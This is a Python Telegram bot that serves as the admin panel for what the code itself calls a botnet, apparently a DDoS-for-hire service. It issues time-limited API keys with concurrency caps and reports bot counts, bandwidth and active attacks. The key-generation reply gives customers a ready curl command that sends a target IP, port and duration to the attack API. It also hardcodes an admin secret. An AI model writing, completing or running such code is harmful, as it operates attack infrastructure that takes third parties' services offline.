#!/usr/bin/env python3
# admin_telegram.py – Telegram bot to generate/revoke API keys
import os
import logging
from datetime import datetime, timedelta
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ContextTypes
import requests

# ========== CONFIG ==========
BOT_TOKEN = "YOUR_TELEGRAM_BOT_TOKEN"
ADMIN_IDS = [123456789]  # Your Telegram user ID
API_BASE_URL = "http://YOUR_API_IP:5000"  # Your API server
ADMIN_SECRET = "CHUMT_ADMIN_159357"

# ========== COMMANDS ==========
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        await update.message.reply_text("❌ Unauthorized")
        return
    await update.message.reply_text(
        "🔥 *API Key Manager* 🔥\n\n"
        "/genkey `<days>` `<concurrent>` – Generate new API key\n"
        "/revoke `<api_key>` – Revoke a key\n"
        "/listkeys – Show all keys\n"
        "/stats – Show statistics\n"
        "/help – This message",
        parse_mode="Markdown"
    )

async def genkey(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        return
    try:
        days = int(context.args[0])
        concurrent = int(context.args[1])
        if days <= 0 or concurrent <= 0:
            raise ValueError
    except:
        await update.message.reply_text("Usage: /genkey <days> <max_concurrent>\nExample: /genkey 30 2")
        return
    
    resp = requests.post(f"{API_BASE_URL}/api/admin/genkey", json={
        "admin_secret": ADMIN_SECRET,
        "days": days,
        "max_concurrent": concurrent
    })
    if resp.status_code == 200:
        data = resp.json()
        await update.message.reply_text(
            f"✅ *API Key Generated*\n\n"
            f"🔑 `{data['api_key']}`\n"
            f"🌐 URL: `{data['api_url']}`\n"
            f"📅 Expires: {data['expires_days']} days\n"
            f"⚡ Max Concurrent: {data['max_concurrent']}\n\n"
            f"Use it like:\n"
            f"```\ncurl -X POST {data['api_url']} \\\n  -H 'Content-Type: application/json' \\\n  -d '{{\"api_key\":\"{data['api_key']}\",\"ip\":\"TARGET\",\"port\":80,\"duration\":60}}'\n```",
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text("❌ Failed to generate key.")

async def revoke(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        return
    if not context.args:
        await update.message.reply_text("Usage: /revoke <api_key>")
        return
    api_key = context.args[0]
    # Call your API revoke endpoint (you need to implement in api.py)
    # For simplicity, we'll directly update MongoDB. But here we assume you have a revoke endpoint.
    await update.message.reply_text("Revoke endpoint not implemented yet. You can delete from MongoDB manually.")

async def listkeys(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        return
    # You need an endpoint /api/admin/listkeys. For brevity, we skip.
    await update.message.reply_text("Please implement /api/admin/listkeys in api.py")

async def stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        return
    # Call your API stats
    resp = requests.get(f"{API_BASE_URL}/api/v1/bots")
    if resp.status_code == 200:
        data = resp.json()
        await update.message.reply_text(
            f"📊 *Botnet Status*\n"
            f"🤖 Total bots: {data['total_bots']}\n"
            f"✅ Online bots: {data['online_bots']}\n"
            f"🌊 Total bandwidth: {data['total_bandwidth_gbps']} Gbps\n"
            f"⚔️ Active attacks: {data['active_attacks']}"
        )
    else:
        await update.message.reply_text("API unreachable.")

async def help_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await start(update, context)

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("genkey", genkey))
    app.add_handler(CommandHandler("revoke", revoke))
    app.add_handler(CommandHandler("listkeys", listkeys))
    app.add_handler(CommandHandler("stats", stats))
    app.add_handler(CommandHandler("help", help_cmd))
    print("🤖 Admin bot started...")
    app.run_polling()

if __name__ == "__main__":
    main()